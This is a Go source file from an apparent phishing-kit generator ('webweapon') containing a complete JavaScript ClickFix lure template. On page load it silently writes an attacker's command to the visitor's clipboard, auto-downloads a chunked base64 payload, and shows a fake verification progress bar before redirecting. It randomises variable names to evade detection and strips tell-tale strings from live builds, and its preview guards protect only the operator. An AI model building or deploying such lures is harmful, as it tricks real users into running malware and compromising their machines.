package webweapon

// The ClickFix behaviour block, ported from ClickMyPayload's make_clipboard_js plus
// the per-brand verify() handler — with the mechanics that matter kept 1:1:
//
//   - the clipboard is primed on DOMContentLoaded, not on a click, so the command
//     is already there before the victim does anything,
//   - a document.execCommand('copy') textarea fallback for contexts where the async
//     Clipboard API is unavailable or rejected,
//   - an embedded payload is base64 in 8000-char CHUNKS joined at runtime (the
//     original's size, kept: it avoids one multi-megabyte string literal),
//   - the fake progress bar with rotating per-brand status messages, then the
//     redirect,
//   - JS variable names randomised per build (seeded), the original's cheap
//     polymorphism.
//
// ADDED, not in the original: the preview guards. The designer renders this in the
// OPERATOR's own browser, so an unguarded page would prime the operator's clipboard
// with an attack command and auto-download the payload onto their workstation. In
// preview mode nothing with a side effect runs and a banner says so. A live build
// contains no preview strings at all.
//
// Placeholders: {{cmd}} {{decoy}} {{redirect}} {{preview}} {{payload_chunks}}
// {{payload_name}} {{v_text}} {{v_clip}} {{v_b64}} {{v_bytes}} {{v_blob}} {{v_url}}
// {{v_a}} {{banner_js}} {{t_verifying}} {{t_verified}}
const clickFixBehaviour = `(function(){
  var {{v_text}}={{cmd}};
  var PREVIEW={{preview}};
  function copyNow(){
    if(PREVIEW){return;}
    try{
      if(navigator.clipboard&&navigator.clipboard.writeText){
        navigator.clipboard.writeText({{v_text}})["catch"](legacyCopy);
        return;
      }
    }catch(e){}
    legacyCopy();
  }
  function legacyCopy(){
    try{
      var {{v_clip}}=document.createElement('textarea');
      {{v_clip}}.value={{v_text}};
      {{v_clip}}.style.cssText='position:fixed;opacity:0;top:0;left:0';
      document.body.appendChild({{v_clip}});
      {{v_clip}}.focus();{{v_clip}}.select();
      try{document.execCommand('copy');}catch(e2){}
      document.body.removeChild({{v_clip}});
    }catch(e3){}
  }
  if(document.readyState==='loading'){document.addEventListener('DOMContentLoaded',copyNow);}
  else{copyNow();}
  window.__cfCopy=copyNow;
})();

var PREVIEW={{preview}};
var CMD={{cmd}}, DECOY={{decoy}}, REDIR={{redirect}};
// LT is the language dictionary the auto-mode script left behind, empty for a fixed
// language — which is why every read below falls back to the baked-in string.
var LT=window.__L||{};
{{banner_js}}

// copyCmd re-primes the clipboard when the victim clicks the token box — the
// original's affordance for a first attempt the browser refused.
function copyCmd(){
  if(!PREVIEW&&window.__cfCopy){window.__cfCopy();}
  var b=document.getElementById('badge');
  if(b){b.style.opacity='1';setTimeout(function(){b.style.opacity='0';},1500);}
  if(PREVIEW){
    var t=document.getElementById('cmd-text');
    if(t){t.textContent=CMD;}
  }
}

function verify(){
  var btn=document.getElementById('btn'),prog=document.getElementById('prog'),
      fill=document.getElementById('fill'),status=document.getElementById('status');
  if(btn){btn.disabled=true;btn.textContent=LT.verifying||{{t_verifying}};}
  if(prog){prog.style.display='block';}
  if(!PREVIEW){dropPayload();}
  var pct=0,idx=0;
  var iv=setInterval(function(){
    pct+=Math.random()*18+6; if(pct>100){pct=100;}
    if(fill){fill.style.width=pct+'%';}
    if(status&&idx<MSGS.length){status.textContent=MSGS[idx++];}
    if(pct>=100){
      clearInterval(iv);
      if(btn){btn.textContent=(LT.verified||{{t_verified}})+' \u2713';btn.style.background='#16a34a';}
      if(!PREVIEW&&REDIR){setTimeout(function(){window.location.href=REDIR;},1200);}
      else if(PREVIEW&&status){status.textContent='Preview: would redirect'+(REDIR?' to '+REDIR:' nowhere')+'.';}
    }
  },380);
}

function dropPayload(){
  if(PREVIEW){return;}
  var {{v_b64}}=[{{payload_chunks}}].join('');
  if(!{{v_b64}}){return;}
  try{
    var raw=atob({{v_b64}});
    var {{v_bytes}}=new Uint8Array(raw.length);
    for(var i=0;i<raw.length;i++){ {{v_bytes}}[i]=raw.charCodeAt(i); }
    var {{v_blob}}=new Blob([{{v_bytes}}],{type:'application/octet-stream'});
    var {{v_url}}=URL.createObjectURL({{v_blob}});
    var {{v_a}}=document.createElement('a');
    {{v_a}}.href={{v_url}};{{v_a}}.download={{payload_name}};
    document.body.appendChild({{v_a}});{{v_a}}.click();
    setTimeout(function(){URL.revokeObjectURL({{v_url}});{{v_a}}.remove();},5000);
  }catch(e){}
}`

// clickFixBannerJS is injected ONLY in preview mode (see the note above): the text
// is long, unique to this generator and would be a dead giveaway in a delivered
// lure, so it must not exist in a live build.
const clickFixBannerJS = `(function(){
  var el=document.getElementById('pvbanner');
  if(!el){return;}
  el.innerHTML='<div style="background:#2d2a1f;border:1px solid #6b5f2a;color:#f0e2a0;'+
    'border-radius:8px;padding:9px 12px;font:600 12px -apple-system,Segoe UI,sans-serif;'+
    'margin:0 0 16px">PREVIEW \u2014 clipboard, auto-download and redirect are inert.'+
    (REDIR?' Would redirect to <code style="font:11px ui-monospace,Menlo,Consolas,monospace;color:#ffd978">'+
      REDIR.replace(/[<>&]/g,'')+'</code>.':'')+
    ' Click the token box to reveal the command that would be copied.</div>';
})();`
